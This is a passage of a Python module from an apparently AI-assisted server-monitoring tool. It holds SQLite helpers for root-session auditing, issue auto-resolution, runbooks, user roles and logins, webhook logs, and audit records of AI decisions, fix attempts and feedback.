        "SELECT id, tty, connected_at FROM root_audit WHERE server = ? AND is_active = 1",
        (hostname,)
    ).fetchall()
    existing = {(r[1], r[2]): r[0] for r in rows}

    seen, new_count = set(), 0
    for s in sessions:
        connected_at = _normalize_since(s['since'], now)
        ident = (s['tty'], connected_at)
        seen.add(ident)
        row_id = existing.get(ident)
        auth = [s.get(k) or None for k in ('auth', 'key_type', 'key_fp', 'key_owner', 'key_account')]
        if row_id is not None:
            # Only fill in login details — an older agent does not send them.
            conn.execute("UPDATE root_audit SET last_seen = ?, ip = ?, auth_method = COALESCE(?, auth_method), "
                         "key_type = COALESCE(?, key_type), key_fp = COALESCE(?, key_fp), "
                         "key_owner = COALESCE(?, key_owner), key_account = COALESCE(?, key_account) WHERE id = ?",
                         (now, s['ip'], *auth, row_id))
        else:
            conn.execute(
                "INSERT INTO root_audit (server, ip, tty, connected_at, is_active, last_seen, origin, "
                "auth_method, key_type, key_fp, key_owner, key_account) "
                "VALUES (?, ?, ?, ?, 1, ?, 'agent', ?, ?, ?, ?, ?)",
                (hostname, s['ip'], s['tty'], connected_at, now, *auth)
            )
            new_count += 1

    stale = [rid for ident, rid in existing.items() if ident not in seen]
    for rid in stale:
        conn.execute("UPDATE root_audit SET disconnected_at = ?, is_active = 0 WHERE id = ?",
                     (now, rid))
    return new_count, len(seen) - new_count, len(stale)


def reconcile_agent_issues(hostname: str, reported_keys: set) -> list:
    """After each agent ingest: resolve active issues not in reported_keys.

    missing_count is incremented each time an issue is absent from the report.
    When it reaches AUTO_RESOLVE_MISSING_COUNT the issue is auto-resolved.
    Returns list of auto-resolved keys.
    """
    from .state_issues import _archive_problem
    threshold = getattr(config, 'AUTO_RESOLVE_MISSING_COUNT', 3)
    resolved = []
    try:
        with db_lock:
            conn = _get_conn()
            try:
                rows = conn.execute(
                    "SELECT key, missing_count FROM problems "
                    "WHERE status = 'active' AND key LIKE ?",
                    (f"AGENT|{hostname}|%",)
                ).fetchall()
                for row_key, m_count in rows:
                    if row_key in reported_keys:
                        if (m_count or 0) > 0:
                            conn.execute("UPDATE problems SET missing_count=0 WHERE key=?", (row_key,))
                    else:
                        new_count = (m_count or 0) + 1
                        if new_count >= threshold:
                            _archive_problem(conn, row_key, reason='agent_report_ok')
                            conn.execute(
                                "UPDATE actions SET status='resolved_auto' WHERE problem_key=? AND status='pending'",
                                (row_key,)
                            )
                            conn.execute("DELETE FROM problems WHERE key=?", (row_key,))
                            resolved.append(row_key)
                            logger.info(f"Auto-resolved (missing {new_count}x): {row_key}")
                        else:
                            conn.execute(
                                "UPDATE problems SET missing_count=? WHERE key=?",
                                (new_count, row_key)
                            )
                conn.commit()
            finally:
                conn.close()
    except Exception as e:
        logger.error(f"reconcile_agent_issues error: {e}")
    return resolved


def auto_resolve_old_problems(days: int = 7):
    """Housekeeping: delete old resolved problems and time-based resolve stale active issues.

    Per-channel expiry from config.ISSUE_EXPIRY_DAYS: {channel: days}.
    Falls back to global AUTO_RESOLVE_HOURS for ONLINE-agent issues.
    """
    from .state_issues import _archive_problem
    with db_lock:
        try:
            conn = _get_conn()
            c = conn.cursor()
            # Purge old resolved/deleted problems
            c.execute(
                "DELETE FROM problems WHERE last_seen < datetime('now', ?) AND status NOT IN ('active', 'validating')",
                (f'-{days} days',)
            )
            deleted = c.rowcount
            conn.commit()

            # Per-channel expiry (025): active issues older than channel threshold → auto-resolve
            expiry_map = getattr(config, 'ISSUE_EXPIRY_DAYS', {})
            expiry_resolved = 0
            for channel, exp_days in expiry_map.items():
                try:
                    exp_secs = int(float(exp_days) * 86400)  # SQLite: whole seconds
                    stale_ch = conn.execute(
                        "SELECT key FROM problems WHERE status='active' AND LOWER(channel_type)=? "
                        "AND julianday(replace(last_seen,'T',' ')) < julianday('now', ?)",
                        (channel.lower(), f'-{exp_secs} seconds')
                    ).fetchall()
                    for (key,) in stale_ch:
                        _archive_problem(conn, key, reason='channel_expiry')
                        conn.execute(
                            "UPDATE actions SET status='resolved_auto' WHERE problem_key=? AND status='pending'",
                            (key,)
                        )
                        conn.execute("DELETE FROM problems WHERE key=?", (key,))
                        expiry_resolved += 1
                except Exception as e:
                    logger.error(f"auto_resolve expiry channel={channel}: {e}")
            if expiry_resolved:
                logger.info(f"auto_resolve: issue_expiry removed {expiry_resolved} issues (per-channel)")
            conn.commit()

            # Time-based auto-resolve: active issues from ONLINE agents not updated in N hours
            hours = getattr(config, 'AUTO_RESOLVE_HOURS', 4)
            stale = conn.execute("""
                SELECT p.key FROM problems p
                WHERE p.status = 'active'
                  AND p.last_seen < datetime('now', ?)
                  AND EXISTS (
                      SELECT 1 FROM agents a
                      WHERE a.status = 'ONLINE'
                        AND json_extract(p.details, '$.host') = a.hostname
                  )
            """, (f'-{hours} hours',)).fetchall()
            for (key,) in stale:
                _archive_problem(conn, key, reason='agent_silent')
                conn.execute(
                    "UPDATE actions SET status='resolved_auto' WHERE problem_key=? AND status='pending'",
                    (key,)
                )
                conn.execute("DELETE FROM problems WHERE key=?", (key,))
            if stale:
                logger.info(f"auto_resolve: time-based removed {len(stale)} stale issues (>{hours}h no update)")

            conn.commit()
            conn.close()
            if deleted:
                logger.info(f"auto_resolve: purged {deleted} old resolved problems")
        except Exception as e:
            logger.error(f"auto_resolve_old_problems error: {e}")

def get_runbook(issue_type: str) -> dict | None:
    try:
        conn = _get_conn()
        row = conn.execute(
            "SELECT id, issue_type, plugin, channel, content, created_by, updated_at FROM runbooks WHERE issue_type=?",
            (issue_type,)
        ).fetchone()
        conn.close()
        if row:
            return dict(zip(['id','issue_type','plugin','channel','content','created_by','updated_at'], row))
    except Exception as e:
        logger.error(f"get_runbook: {e}")
    return None

def save_runbook(issue_type: str, content: str, plugin: str = '', channel: str = '', created_by: str = 'AI') -> bool:
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute(
                "INSERT INTO runbooks (issue_type, plugin, channel, content, created_by, updated_at) VALUES (?,?,?,?,?,datetime('now')) "
                "ON CONFLICT(issue_type) DO UPDATE SET content=excluded.content, updated_at=excluded.updated_at, created_by=excluded.created_by",
                (issue_type, plugin, channel, content, created_by)
            )
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"save_runbook: {e}")
            return False

def list_runbooks() -> list:
    with db_lock:
        try:
            conn = _get_conn()
            conn.row_factory = sqlite3.Row
            rows = conn.execute("SELECT id, issue_type, plugin, channel, created_by, updated_at FROM runbooks ORDER BY updated_at DESC").fetchall()
            conn.close()
            return [dict(r) for r in rows]
        except Exception as e:
            logger.error(f"list_runbooks: {e}")
            return []

def delete_runbook(runbook_id: int) -> bool:
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM runbooks WHERE id=?", (runbook_id,))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"delete_runbook: {e}")
            return False

def get_agent_labels(hostname: str) -> dict:
    """Return labels dict for an agent. Always returns a dict."""
    try:
        conn = _get_conn()
        row = conn.execute("SELECT labels FROM agents WHERE hostname=?", (hostname,)).fetchone()
        conn.close()
        if row and row[0]:
            return json.loads(row[0])
    except Exception:
        pass
    return {}


def set_agent_labels(hostname: str, labels: dict) -> bool:
    """Set labels dict for an agent. Merges with existing labels."""
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("UPDATE agents SET labels=? WHERE hostname=?",
                         (json.dumps(labels), hostname))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"set_agent_labels error: {e}")
            return False


def get_all_user_roles() -> list:
    try:
        conn = _get_conn()
        conn.row_factory = sqlite3.Row
        rows = conn.execute("SELECT username, role, updated_at FROM user_roles ORDER BY username").fetchall()
        conn.close()
        return [{"username": r['username'], "role": r['role'], "updated_at": r['updated_at'], "source": "db"} for r in rows]
    except Exception as e:
        logger.error(f"get_all_user_roles: {e}")
        return []

def set_user_role(username: str, role: str):
    with db_lock:
        try:
            conn = _get_conn()
            now = datetime.now(timezone.utc).isoformat()
            conn.execute(
                "INSERT INTO user_roles (username, role, updated_at) VALUES (?, ?, ?) "
                "ON CONFLICT(username) DO UPDATE SET role=excluded.role, updated_at=excluded.updated_at",
                (username, role, now)
            )
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"set_user_role: {e}")

def delete_user_role(username: str):
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM user_roles WHERE username = ?", (username,))
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"delete_user_role: {e}")

def user_audit_login(username: str, ip: str = '', auth_source: str = 'local'):
    """Records a login. Called from the single place every login passes through.

    Thanks to this, even an LDAP user whose role nobody set manually has a record —
    `user_roles` contains only those whose role someone changed.
    """
    with db_lock:
        try:
            now = datetime.now(timezone.utc).isoformat()
            conn = _get_conn()
            is_new = conn.execute("SELECT 1 FROM user_audit WHERE username = ?", (username,)).fetchone() is None
            conn.execute(
                "INSERT INTO user_audit (username, auth_source, first_seen, last_login, last_ip, login_count) "
                "VALUES (?,?,?,?,?,1) "
                "ON CONFLICT(username) DO UPDATE SET "
                "  last_login=excluded.last_login, last_ip=excluded.last_ip, "
                "  auth_source=excluded.auth_source, "
                "  login_count=user_audit.login_count+1",
                (username, auth_source, now, now, ip)
            )
            conn.commit()
            conn.close()
            return is_new
        except Exception as e:
            logger.error(f"user_audit_login: {e}")
    return False

def user_audit_add_online(username: str, seconds: int):
    """Adds the served session time. Ignores negative or nonsensical values."""
    if not username or seconds <= 0 or seconds > 86400 * 7:
        return
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("UPDATE user_audit SET online_seconds = online_seconds + ? WHERE username = ?",
                         (int(seconds), username))
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"user_audit_add_online: {e}")

def get_user_audit() -> list:
    """User audit including the currently set role and the number of live sessions."""
    try:
        conn = _get_conn()
        # No row_factory: `sqlite3` here is the stdlib, but __main__ injects
        # pysqlite3 into sys.modules, so the connection is pysqlite3 and the stdlib
        # sqlite3.Row rejects it ("Row() argument 1 must be sqlite3.Cursor").
        # In production it works only by luck of import order. So column names
        # are taken from the cursor.
        cur = conn.execute(
            "SELECT a.username, a.auth_source, a.first_seen, a.last_login, a.last_ip, "
            "       a.login_count, a.online_seconds, r.role, "
            "       (SELECT COUNT(*) FROM active_sessions s WHERE s.username = a.username) AS active_sessions "
            "FROM user_audit a LEFT JOIN user_roles r ON r.username = a.username "
            "ORDER BY a.last_login DESC"
        )
        cols = [c[0] for c in cur.description]
        rows = [dict(zip(cols, r)) for r in cur.fetchall()]
        conn.close()
        return rows
    except Exception as e:
        logger.error(f"get_user_audit: {e}")
        return []

def get_setting(key: str, default=None):
    try:
        conn = _get_conn()
        row = conn.execute("SELECT value FROM kv_settings WHERE key=?", (key,)).fetchone()
        conn.close()
        return row[0] if row else default
    except Exception as e:
        logger.error(f"get_setting: {e}")
        return default

def set_setting(key: str, value: str):
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute(
                "INSERT INTO kv_settings(key, value, updated_at) VALUES(?,?,datetime('now')) "
                "ON CONFLICT(key) DO UPDATE SET value=excluded.value, updated_at=excluded.updated_at",
                (key, value)
            )
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"set_setting: {e}")

def log_webhook_delivery(url: str, event: str, status_code=None, ok: bool = False,
                         latency_ms=None, error: str = ''):
    """406: Records an outbound webhook delivery (max 500 records)."""
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute(
                "INSERT INTO webhook_deliveries (url, event, status_code, ok, latency_ms, error) "
                "VALUES (?,?,?,?,?,?)",
                (url[:300], event[:60], status_code, 1 if ok else 0, latency_ms, error[:200])
            )
            conn.execute(
                "DELETE FROM webhook_deliveries WHERE id NOT IN "
                "(SELECT id FROM webhook_deliveries ORDER BY id DESC LIMIT 500)"
            )
            conn.commit()
            conn.close()
        except Exception as e:
            logger.debug(f"log_webhook_delivery: {e}")

def get_webhook_deliveries(limit: int = 100) -> list:
    try:
        conn = _get_conn()
        rows = conn.execute(
            "SELECT url, event, status_code, ok, latency_ms, error, created_at "
            "FROM webhook_deliveries ORDER BY id DESC LIMIT ?", (limit,)
        ).fetchall()
        conn.close()
        cols = ['url', 'event', 'status_code', 'ok', 'latency_ms', 'error', 'created_at']
        return [dict(zip(cols, r)) for r in rows]
    except Exception as e:
        logger.error(f"get_webhook_deliveries: {e}")
        return []

_AUDIT_COLS = ['id', 'kind', 'model', 'problem_key', 'host', 'prompt', 'response',
               'outcome', 'executed', 'suspicious', 'username', 'created_at']

# Prompts and responses can be long; we store only enough to understand the decision
# in retrospect, not so much that the DB grows forever.
_AUDIT_PROMPT_MAX = 4000
_AUDIT_RESPONSE_MAX = 4000


def record_ai_decision(kind: str, prompt: str = '', response: str = '', model: str = '',
                       problem_key: str = '', host: str = '', outcome: str = '',
                       executed: bool = False, suspicious: bool = False,
                       username: str = '') -> int | None:
    """545: Records what the model received, what it returned and what came of it."""
    with db_lock:
        try:
            conn = _get_conn()
            cur = conn.execute(
                "INSERT INTO ai_audit (kind, model, problem_key, host, prompt, response, "
                "outcome, executed, suspicious, username) VALUES (?,?,?,?,?,?,?,?,?,?)",
                (str(kind)[:32], str(model)[:64], str(problem_key)[:200], str(host)[:100],
                 str(prompt or '')[:_AUDIT_PROMPT_MAX], str(response or '')[:_AUDIT_RESPONSE_MAX],
                 str(outcome)[:500], 1 if executed else 0, 1 if suspicious else 0,
                 str(username)[:64]))
            conn.commit()
            rid = cur.lastrowid
            conn.close()
            return rid
        except Exception as e:
            logger.error(f"record_ai_decision: {e}")
            return None


def update_ai_decision(audit_id: int, outcome: str = '', executed: bool | None = None) -> bool:
    """545: Fills in how the decision turned out (the intervention happens only after the write)."""
    with db_lock:
        try:
            conn = _get_conn()
            if executed is None:
                conn.execute("UPDATE ai_audit SET outcome=? WHERE id=?",
                             (str(outcome)[:500], int(audit_id)))
            else:
                conn.execute("UPDATE ai_audit SET outcome=?, executed=? WHERE id=?",
                             (str(outcome)[:500], 1 if executed else 0, int(audit_id)))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"update_ai_decision: {e}")
            return False


def get_ai_audit(kind: str = '', problem_key: str = '', limit: int = 50,
                 only_executed: bool = False) -> list:
    """545: Look up AI decisions."""
    try:
        where, params = [], []
        if kind:
            where.append("kind=?"); params.append(str(kind))
        if problem_key:
            where.append("problem_key=?"); params.append(str(problem_key))
        if only_executed:
            where.append("executed=1")
        clause = (" WHERE " + " AND ".join(where)) if where else ""
        params.append(int(limit))
        conn = _get_conn()
        try:
            rows = conn.execute(
                f"SELECT {','.join(_AUDIT_COLS)} FROM ai_audit{clause} "
                "ORDER BY id DESC LIMIT ?", params).fetchall()
        finally:
            conn.close()
        return [dict(zip(_AUDIT_COLS, r)) for r in rows]
    except Exception as e:
        logger.error(f"get_ai_audit: {e}")
        return []


def prune_ai_audit(days: int = 90) -> int:
    """545: The audit must not pile up forever."""
    with db_lock:
        try:
            conn = _get_conn()
            cur = conn.execute("DELETE FROM ai_audit WHERE created_at < datetime('now', ?)",
                               (f'-{int(days)} days',))
            conn.commit()
            n = cur.rowcount
            conn.close()
            return n
        except Exception as e:
            logger.error(f"prune_ai_audit: {e}")
            return 0


_FIX_COLS = ['id', 'problem_key', 'host', 'plugin_name', 'command', 'applied_by',
             'applied_at', 'verify_after', 'status', 'verdict_detail', 'verified_at']


def record_fix_attempt(problem_key: str, command: str, host: str = '',
                       plugin_name: str = '', applied_by: str = '',
                       wait_min: int | None = None) -> int | None:
    """486: Records an intervention to be verified later. Returns the attempt id."""
    from . import fix_verify
    from datetime import datetime, timezone
    with db_lock:
        try:
            conn = _get_conn()
            cur = conn.execute(
                "INSERT INTO fix_attempts (problem_key, host, plugin_name, command, "
                "applied_by, applied_at, verify_after) VALUES (?,?,?,?,?,?,?)",
                (str(problem_key)[:200], str(host)[:100], str(plugin_name)[:100],
                 str(command)[:1000], str(applied_by)[:64],
                 datetime.now(timezone.utc).isoformat(), fix_verify.wait_until(wait_min))
            )
            conn.commit()
            rid = cur.lastrowid
            conn.close()
            return rid
        except Exception as e:
            logger.error(f"record_fix_attempt: {e}")
            return None


def get_pending_fix_attempts(limit: int = 100) -> list:
    """486: Attempts waiting for evaluation."""
    try:
        conn = _get_conn()
        try:
            rows = conn.execute(
                f"SELECT {','.join(_FIX_COLS)} FROM fix_attempts "
                "WHERE status='pending' ORDER BY verify_after LIMIT ?", (int(limit),)
            ).fetchall()
        finally:
            conn.close()
        return [dict(zip(_FIX_COLS, r)) for r in rows]
    except Exception as e:
        logger.error(f"get_pending_fix_attempts: {e}")
        return []


def get_fix_attempts(problem_key: str = '', limit: int = 50) -> list:
    """486: Intervention history — for a specific issue, or the latest across all."""
    try:
        conn = _get_conn()
        try:
            if problem_key:
                rows = conn.execute(
                    f"SELECT {','.join(_FIX_COLS)} FROM fix_attempts "
                    "WHERE problem_key=? ORDER BY id DESC LIMIT ?",
                    (str(problem_key), int(limit))).fetchall()
            else:
                rows = conn.execute(
                    f"SELECT {','.join(_FIX_COLS)} FROM fix_attempts "
                    "ORDER BY id DESC LIMIT ?", (int(limit),)).fetchall()
        finally:
            conn.close()
        return [dict(zip(_FIX_COLS, r)) for r in rows]
    except Exception as e:
        logger.error(f"get_fix_attempts: {e}")
        return []


def close_fix_attempt(attempt_id: int, status: str, detail: str = '') -> bool:
    """486: Closes an attempt with a verdict.

    The `status='pending'` condition prevents double evaluation if the scheduler
    and a manual verification from the UI hit at the same time.
    """
    from datetime import datetime, timezone
    with db_lock:
        try:
            conn = _get_conn()
            cur = conn.execute(
                "UPDATE fix_attempts SET status=?, verdict_detail=?, verified_at=? "
                "WHERE id=? AND status='pending'",
                (str(status)[:16], str(detail)[:500],
                 datetime.now(timezone.utc).isoformat(), int(attempt_id)))
            conn.commit()
            changed = cur.rowcount
            conn.close()
            return changed > 0
        except Exception as e:
            logger.error(f"close_fix_attempt: {e}")
            return False


def _suggestion_hash(text: str) -> str:
    """Fingerprint of a proposal for comparing "this was already rejected once"."""
    import hashlib
    norm = ' '.join(str(text or '').lower().split())
    return hashlib.sha256(norm.encode()).hexdigest()[:24] if norm else ''


def record_ai_feedback(kind: str, rating: str, suggestion: str = '', problem_key: str = '',
                       plugin_name: str = '', host: str = '', reason: str = '',
                       username: str = '') -> bool:
    """526/527: Stores a rating of an AI answer or a rejection of a proposal."""
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute(
                "INSERT INTO ai_feedback (kind, rating, problem_key, plugin_name, host, "
                "suggestion, suggestion_hash, reason, username) VALUES (?,?,?,?,?,?,?,?,?)",
                (str(kind)[:32], str(rating)[:16], str(problem_key)[:200],
                 str(plugin_name)[:100], str(host)[:100], str(suggestion)[:1000],
                 _suggestion_hash(suggestion), str(reason)[:500], str(username)[:64])
            )
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"record_ai_feedback: {e}")
            return False


def was_suggestion_rejected(suggestion: str, plugin_name: str = '') -> dict | None:
    """527: Was this proposal already rejected? Returns the last rejection or None.

    A fingerprint of the normalised text is compared, so minor formatting differences
    (spaces, letter case) do not cause the proposal to be offered again.
    """
    h = _suggestion_hash(suggestion)
    if not h:
        return None
    try:
        conn = _get_conn()
        try:
            row = conn.execute(
                "SELECT reason, username, created_at, COUNT(*) FROM ai_feedback "
                "WHERE suggestion_hash=? AND rating IN ('down','rejected') "
                "AND (?='' OR plugin_name=?) "
                "GROUP BY suggestion_hash ORDER BY created_at DESC LIMIT 1",
                (h, plugin_name or '', plugin_name or '')
            ).fetchone()
        finally:
            conn.close()
        if not row:
            return None
        return {"reason": row[0], "by": row[1], "at": row[2], "times": row[3]}
    except Exception as e:
        logger.debug(f"was_suggestion_rejected: {e}")
        return None


def get_ai_feedback_stats(days: int = 30) -> dict:
    """526: AI quality summary — how many answers were useful."""
    try:
        conn = _get_conn()
        try:
            rows = conn.execute(
                "SELECT kind, rating, COUNT(*) FROM ai_feedback "
                "WHERE created_at > datetime('now', ?) GROUP BY kind, rating",
                (f'-{int(days)} days',)
            ).fetchall()
            recent = conn.execute(
                "SELECT kind, rating, host, plugin_name, substr(suggestion,1,120), "
                "reason, username, created_at FROM ai_feedback "
                "ORDER BY id DESC LIMIT 20"
            ).fetchall()
        finally:
            conn.close()
    except Exception as e:
        logger.error(f"get_ai_feedback_stats: {e}")
        return {"by_kind": {}, "totals": {}, "recent": []}

    by_kind: dict = {}
    totals: dict = {}
    for kind, rating, cnt in rows:
        by_kind.setdefault(kind, {})[rating] = cnt
        totals[rating] = totals.get(rating, 0) + cnt
    good = totals.get('up', 0) + totals.get('applied', 0)
    bad = totals.get('down', 0) + totals.get('rejected', 0)
    cols = ['kind', 'rating', 'host', 'plugin_name', 'suggestion', 'reason', 'username', 'created_at']
    return {
        "by_kind": by_kind, "totals": totals, "days": days,
        "useful_pct": round(good / (good + bad) * 100, 1) if (good + bad) else None,
        "recent": [dict(zip(cols, r)) for r in recent],
    }


_token_stats_lock = threading.Lock()

def record_token_usage(tokens_in: int, tokens_out: int):
    """435: Adds AI tokens to the daily statistics (kv_settings 'ai_token_stats', 30 days).
    Shared between chat_service.execute_ollama and the ollama_service queue worker."""
    if not (tokens_in or tokens_out):
        return
    with _token_stats_lock:
        try:
            raw = get_setting('ai_token_stats')
            stats = json.loads(raw) if raw else {}
            today = datetime.now().strftime('%Y-%m-%d')
            day = stats.setdefault(today, {"in": 0, "out": 0, "requests": 0})
            day["in"] += int(tokens_in)
            day["out"] += int(tokens_out)
            day["requests"] += 1
            for k in sorted(stats)[:-30]:
                del stats[k]
            set_setting('ai_token_stats', json.dumps(stats))
        except Exception as e:
            logger.debug(f"record_token_usage: {e}")
